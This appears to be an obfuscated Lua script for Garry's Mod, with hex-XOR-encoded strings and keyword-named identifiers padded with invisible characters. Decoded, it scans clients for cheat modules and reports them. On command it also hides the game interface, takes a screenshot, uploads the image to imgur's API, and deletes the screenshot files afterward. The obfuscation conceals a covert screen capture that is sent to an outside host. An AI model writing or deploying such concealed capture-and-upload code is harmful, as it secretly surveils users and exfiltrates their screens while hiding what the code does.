(then‪‪[‪‪‪‪‪‪‪'5d7170487f6c5b66776d6a6d'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪in[1]))then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪in[2])end end end )in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()if (‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'414d5d4c574e4a']~=‪‪‪‪‪‪‪'7d767b7b6d7b')then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(6)end end )in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()if (‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'527b707067']~=nil )then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(7)end end )in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()if (‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'595a5f5f4e415d52575b504a4157504a5b4c585f5d5b']~=nil )then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(21)end end )local do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪={[‪‪‪‪‪‪‪'6e767f7d7541726b7f416c7b72717f7a']=11,[‪‪‪‪‪‪‪'737f6e7b66417a7f707d7770']=12,[‪‪‪‪‪‪‪'737f6e7b66417b6d6e']=12,[‪‪‪‪‪‪‪'737f6e7b66417f72727b706a6d']=12,[‪‪‪‪‪‪‪'737f6e7b6641697f7272']=12,[‪‪‪‪‪‪‪'6d7f6d767f41737b706b']=13,[‪‪‪‪‪‪‪'2e416b4178716b707a']=14,[‪‪‪‪‪‪‪'7b666a7b6c707f72']=15,[‪‪‪‪‪‪‪'7f6d6e776c7b416c7b72717f7a']=16,[‪‪‪‪‪‪‪'7f6d6e776c7b416c7b72717f7a']=16,[‪‪‪‪‪‪‪'7d6d416b7072717f7a']=17,[‪‪‪‪‪‪‪'7d6d4172717f7a']=17,[‪‪‪‪‪‪‪'7d6d4172717f7a']=17,[‪‪‪‪‪‪‪'66767f7d7541737b706b']=18}in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪goto in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](‪‪‪‪‪‪‪and[‪‪‪‪‪‪‪'597b6a4a7f7c727b']())do if do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if[‪‪‪‪‪‪‪'7271697b6c'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if)]then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if[‪‪‪‪‪‪‪'7271697b6c'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if)])elseif ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif(‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if)then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(19,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if)break end end end )in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()for goto‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,not‪‪‪‪‪‪‪‪‪‪ in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](‪‪‪‪‪end[‪‪‪‪‪‪‪'597b6a4a7f7c727b']())do for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪else,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪in in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](not‪‪‪‪‪‪‪‪‪‪)do if then‪‪[‪‪‪‪‪‪‪'776d6d6a6c777079'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪else)and ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif(‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪else)then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(20,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪else)break end end end end )in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()local local‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=‪‪‪‪‪‪‪'' for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪until,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](‪‪‪‪‪end[‪‪‪‪‪‪‪'597b6a4a7f7c727b']())do for end‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,else‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪ in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or)do local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or=‪‪‪in[‪‪‪‪‪‪‪'797b6a77707871'](else‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)local ‪‪‪repeat=‪‪‪‪‪‪‪‪do[‪‪‪‪‪‪‪'5b666e72717a7b'](‪‪‪‪‪‪‪'31',‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or[‪‪‪‪‪‪‪'6d716b6c7d7b'])if (#‪‪‪repeat<=2||!‪‪‪‪‪‪‪‪do[‪‪‪‪‪‪‪'7877707a'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or[‪‪‪‪‪‪‪'6d716b6c7d7b'],‪‪‪‪‪‪‪'5e'))&&local‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪!=‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or[‪‪‪‪‪‪‪'6d716b6c7d7b']then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(23,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or[‪‪‪‪‪‪‪'6d716b6c7d7b'])local‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or[‪‪‪‪‪‪‪'6d716b6c7d7b']end end end end )local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or=function (false‪‪‪‪‪,else‪‪‪‪‪‪‪‪‪,continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)local repeat‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪={[‪‪‪‪‪‪‪'6b6c72']=‪‪‪‪‪‪‪'766a6a6e6d2431317f6e77307773796b6c307d7173312d3177737f797b',[‪‪‪‪‪‪‪'737b6a76717a']=‪‪‪‪‪‪‪'6e716d6a',[‪‪‪‪‪‪‪'767b7f7a7b6c6d']={[‪‪‪‪‪‪‪'5f6b6a76716c77647f6a777170']=‪‪‪‪‪‪‪'5d72777b706a33575a3e'..else‪‪‪‪‪‪‪‪‪},[‪‪‪‪‪‪‪'6d6b7d7d7b6d6d']=function (‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif,‪‪‪‪‪‪‪true)‪‪‪‪‪‪‪true=while‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'544d51504a714a7f7c727b'](‪‪‪‪‪‪‪true)if ‪[‪‪‪‪‪‪‪'776d6a7f7c727b'](‪‪‪‪‪‪‪true)then if not ‪‪‪‪‪‪‪true[‪‪‪‪‪‪‪'7a7f6a7f'][‪‪‪‪‪‪‪'72777075']and ‪‪‪‪‪‪‪true[‪‪‪‪‪‪‪'7a7f6a7f'][‪‪‪‪‪‪‪'7b6c6c716c']then continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪()return end continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(‪‪‪‪‪‪‪true[‪‪‪‪‪‪‪'7a7f6a7f'][‪‪‪‪‪‪‪'72777075'])end end ,[‪‪‪‪‪‪‪'787f77727b7a']=function ()continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪()end ,[‪‪‪‪‪‪‪'6e7f6c7f737b6a7b6c6d']={[‪‪‪‪‪‪‪'77737f797b']=while‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'5c7f6d7b282a5b707d717a7b'](false‪‪‪‪‪)}}‪[‪‪‪‪‪‪‪'564a4a4e'](repeat‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)end local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪for=function (return‪‪‪,for‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or(return‪‪‪,for‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,function (false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)if false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪ then ‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'4d6a7f6c6a'](‪‪‪‪‪‪‪'4a71757b706d304c7b697f6c7a6d')‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'496c776a7b4b57706a'](true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,16)‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'496c776a7b4d6a6c777079'](false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'4d7b707a4a714d7b6c687b6c']()end end )end local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪nil=function ()function‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'5d7f6e6a6b6c7b4e77667b726d']()return function‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'5d7f6e6a6b6c7b']({[‪‪‪‪‪‪‪'78716c737f6a']=‪‪‪‪‪‪‪'746e7b79',[‪‪‪‪‪‪‪'76']=‪[‪‪‪‪‪‪‪'4d7d6c56'](),[‪‪‪‪‪‪‪'69']=‪[‪‪‪‪‪‪‪'4d7d6c49'](),[‪‪‪‪‪‪‪'6f6b7f72776a67']=25,[‪‪‪‪‪‪‪'66']=0,[‪‪‪‪‪‪‪'67']=0})end local for‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=function ()‪‪‪‪‪end[‪‪‪‪‪‪‪'4c7b7371687b'](‪‪‪‪‪‪‪'4e6c7b4c7b707a7b6c',‪‪‪‪‪‪‪'537770777079')‪‪‪‪‪end[‪‪‪‪‪‪‪'4c7b7371687b'](‪‪‪‪‪‪‪'4e716d6a4c7b707a7b6c',‪‪‪‪‪‪‪'537770777079')end local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪true=function ()‪‪‪‪‪end[‪‪‪‪‪‪‪'5f7a7a'](‪‪‪‪‪‪‪'4e6c7b4c7b707a7b6c',‪‪‪‪‪‪‪'537770777079',function ()function‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'4d7b6a4c7b707a7b6c4a7f6c797b6a']()end )end local false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=function (‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪local)‪‪‪‪‪end[‪‪‪‪‪‪‪'5f7a7a'](‪‪‪‪‪‪‪'4e716d6a4c7b707a7b6c',‪‪‪‪‪‪‪'537770777079',function ()‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪local(‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪nil())for‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪()end )end local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or=function (else‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪true()false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(else‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)end local while‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=function (‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if)‪[‪‪‪‪‪‪‪'4c6b705d71706d71727b5d7173737f707a'](‪‪‪‪‪‪‪'41416d7d6c7b7b706d76716a4177706a7b6c707f72',‪‪‪‪‪‪‪'726d7d6e2f')‪‪‪‪end[‪‪‪‪‪‪‪'4d77736e727b'](0.2,function ()‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if(‪[‪‪‪‪‪‪‪'7877727b'][‪‪‪‪‪‪‪'4c7b7f7a'](‪‪‪‪‪‪‪'6d7d6c7b7b706d76716a6d31726d7d6e2f30746e79',‪‪‪‪‪‪‪'595f535b'))end )end local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪local=function (false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)‪[‪‪‪‪‪‪‪'4c6b705d71706d71727b5d7173737f707a'](‪‪‪‪‪‪‪'746e7b79',‪‪‪‪‪‪‪'726d7d6e2c')‪‪‪‪end[‪‪‪‪‪‪‪'4d77736e727b'](0.2,function ()false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(‪[‪‪‪‪‪‪‪'7877727b'][‪‪‪‪‪‪‪'4c7b7f7a'](‪‪‪‪‪‪‪'6d7d6c7b7b706d76716a6d31726d7d6e2c30746e79',‪‪‪‪‪‪‪'595f535b'))end )end local elseif‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=function (or‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)‪[‪‪‪‪‪‪‪'796b77'][‪‪‪‪‪‪‪'56777a7b597f737b4b57']()‪[‪‪‪‪‪‪‪'4c6b705d71706d71727b5d7173737f707a'](‪‪‪‪‪‪‪'6d6a7f6c6a737168777b',‪‪‪‪‪‪‪'7a7f6a7f31726d7d6e73',‪‪‪‪‪‪‪'746e79')‪‪‪‪end[‪‪‪‪‪‪‪'4d77736e727b'](1.2,function ()‪[‪‪‪‪‪‪‪'4c6b705d71706d71727b5d7173737f707a'](‪‪‪‪‪‪‪'7b707a737168777b')‪‪‪‪end[‪‪‪‪‪‪‪'4d77736e727b'](1.4,function ()or‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(‪[‪‪‪‪‪‪‪'7877727b'][‪‪‪‪‪‪‪'4c7b7f7a'](‪‪‪‪‪‪‪'7a7f6a7f31726d7d6e732e2e2e2e30746e79',‪‪‪‪‪‪‪'595f535b'))‪‪‪‪end[‪‪‪‪‪‪‪'4d77736e727b'](0.1,function ()local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪end,‪‪‪‪‪goto=‪[‪‪‪‪‪‪‪'7877727b'][‪‪‪‪‪‪‪'5877707a'](‪‪‪‪‪‪‪'7a7f6a7f31726d7d6e73343034',‪‪‪‪‪‪‪'595f535b')for local‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪ in ‪[‪‪‪‪‪‪‪'6e7f776c6d'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪end)do ‪[‪‪‪‪‪‪‪'7877727b'][‪‪‪‪‪‪‪'5a7b727b6a7b'](do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)‪[‪‪‪‪‪‪‪'7877727b'][‪‪‪‪‪‪‪'5a7b727b6a7b'](‪‪‪‪‪‪‪'7a7f6a7f31'..do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)end end )end )end )end local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or={[1]=‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or,[2]=while‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,[3]=‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪local,[4]=elseif‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,}‪[‪‪‪‪‪‪‪'5d72716b7a'][‪‪‪‪‪‪‪'4a71757b704e777d']=function ()‪[‪‪‪‪‪‪‪'4c6b705d71706d71727b5d7173737f707a'](‪‪‪‪‪‪‪'746e7b79416f6b7f72776a67',15)‪[‪‪‪‪‪‪‪'4c6b705d71706d71727b5d7173737f707a'](‪‪‪‪‪‪‪'7d72416d7f687b6d7d6c7b7b706d76716a6d6a716d6a7b7f73',‪‪‪‪‪‪‪'2e')local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪until=‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'4c7b7f7a4b57706a'](16)local nil‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'4c7b7f7a4d6a6c777079']()local local‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'4c7b7f7a4b57706a'](4)local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪end=‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪or[local‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪]‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪end(function (and‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪for(and‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,nil‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪until)end )end
